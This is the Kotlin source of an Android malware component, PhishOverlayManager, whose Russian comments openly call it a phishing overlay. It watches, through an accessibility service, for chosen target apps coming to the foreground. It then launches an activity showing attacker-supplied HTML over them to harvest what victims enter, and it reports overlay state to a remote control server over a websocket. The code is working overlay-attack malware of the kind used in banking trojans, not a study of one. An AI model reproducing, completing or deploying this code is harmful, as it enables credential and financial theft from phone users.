package team159.cc.bg

import android.content.Context
import android.content.Intent
import android.os.Handler
import android.os.Looper
import team159.cc.App
import java.lang.ref.WeakReference
import java.util.concurrent.ConcurrentHashMap

/**
 * Управляет фишинг-активностью поверх целевого приложения.
 * Запускает PhishActivity через startActivity — не требует SYSTEM_ALERT_WINDOW.
 * AccessibilityService (UiAssistBridge) обходит ограничение Android 10+ на
 * запуск activity из фона.
 */
object PhishOverlayManager {

    @Volatile var targetPkgs: Set<String> = emptySet()
    @Volatile var html: String = ""
    @Volatile var mode: String = "manual"   // once | always | manual
    @Volatile var isActive: Boolean = false

    private val TRANSIENT_PKGS = setOf(
        "android",
        "com.android.permissioncontroller",
        "com.google.android.permissioncontroller",
        "com.android.packageinstaller",
        "com.android.vpndialogs",
        "com.google.android.inputmethod.latin",
        "com.touchtype.swiftkey",
        "com.samsung.android.honeyboard",
        "ru.yandex.androidkeyboard",
        "com.baidu.input",
    )

    @Volatile private var overlayVisible: Boolean = false
    @Volatile private var overlayPkg: String = ""
    private val shownOnce = ConcurrentHashMap.newKeySet<String>()

    private val mainHandler = Handler(Looper.getMainLooper())
    private var currentActivity: WeakReference<PhishActivity>? = null
    @Volatile private var lastForegroundPkg: String = ""

    // ─── public API ───────────────────────────────────────────────────────────

    fun start(context: Context, pkgs: Set<String>, htmlContent: String, overlayMode: String) {
        targetPkgs = pkgs
        html = htmlContent
        mode = overlayMode
        isActive = true
        shownOnce.clear()
        reportState(context)
    }

    fun stop(context: Context) {
        isActive = false
        mainHandler.post {
            currentActivity?.get()?.finish()
            currentActivity = null
        }
        overlayVisible = false
        overlayPkg = ""
        reportState(context)
    }

    /** Вызывается из UiAssistBridge при каждой смене foreground-пакета. */
    fun onForeground(context: Context, pkg: String) {
        if (!isActive) return
        // Наш собственный пакет (PhishActivity, KeepAliveActivity, StealthReadActivity…) —
        // игнорируем: это не смена целевого приложения, а наши собственные экраны.
        if (pkg == context.packageName) return
        // Системные диалоги, клавиатура и другие транзитные окна — не меняют целевое приложение.
        if (pkg in TRANSIENT_PKGS) return
        lastForegroundPkg = pkg  // Fix 1: track current foreground for race check in showActivity
        if (pkg in targetPkgs) {
            if (mode == "once" && pkg in shownOnce) return
            if (overlayVisible && overlayPkg == pkg) return  // уже показан
            showActivity(context, pkg)
        } else {
            if (overlayVisible) {
                mainHandler.post {
                    currentActivity?.get()?.finish()
                    currentActivity = null
                }
            }
        }
    }

    // ─── lifecycle callbacks from PhishActivity ───────────────────────────────

    fun onActivityShown(activity: PhishActivity, pkg: String) {
        currentActivity = WeakReference(activity)
        overlayVisible = true
        overlayPkg = pkg
        // Fix 2: do NOT mark shownOnce here — mark only on actual completion (onActivityDone)
        reportState(activity)
    }

    fun onActivityDone(context: Context, pkg: String) {
        overlayVisible = false
        overlayPkg = ""
        currentActivity = null
        // Fix 2: mark as shown only when the user actually completes/submits (done callback)
        if (mode == "once") shownOnce.add(pkg)
        if (mode == "once" && shownOnce.containsAll(targetPkgs)) isActive = false
        reportState(context)
    }

    fun onActivityDestroyed() {
        if (overlayVisible) {
            overlayVisible = false
            overlayPkg = ""
        }
        currentActivity = null
    }

    // ─── private ──────────────────────────────────────────────────────────────

    private fun showActivity(context: Context, pkg: String) {
        mainHandler.post {
            // Fix 1: re-check that the target package is still in foreground before launching
            if (!isActive || lastForegroundPkg != pkg) return@post
            val intent = Intent(context, PhishActivity::class.java).apply {
                putExtra(PhishActivity.EXTRA_PKG, pkg)
                addFlags(
                    Intent.FLAG_ACTIVITY_NEW_TASK or
                    Intent.FLAG_ACTIVITY_REORDER_TO_FRONT
                )
            }
            try { context.startActivity(intent) } catch (_: Exception) {}
        }
    }

    private fun reportState(context: Context) {
        val ws = (context.applicationContext as? App)?.wsClient ?: return
        ws.sendRaw(
            "{\"type\":\"event\",\"event\":\"phish_state\"," +
            "\"active\":$isActive,\"shown\":$overlayVisible," +
            "\"pkg\":\"${overlayPkg.esc()}\"}"
        )
    }

    private fun String.esc() = replace("\\", "\\\\").replace("\"", "\\\"")
}
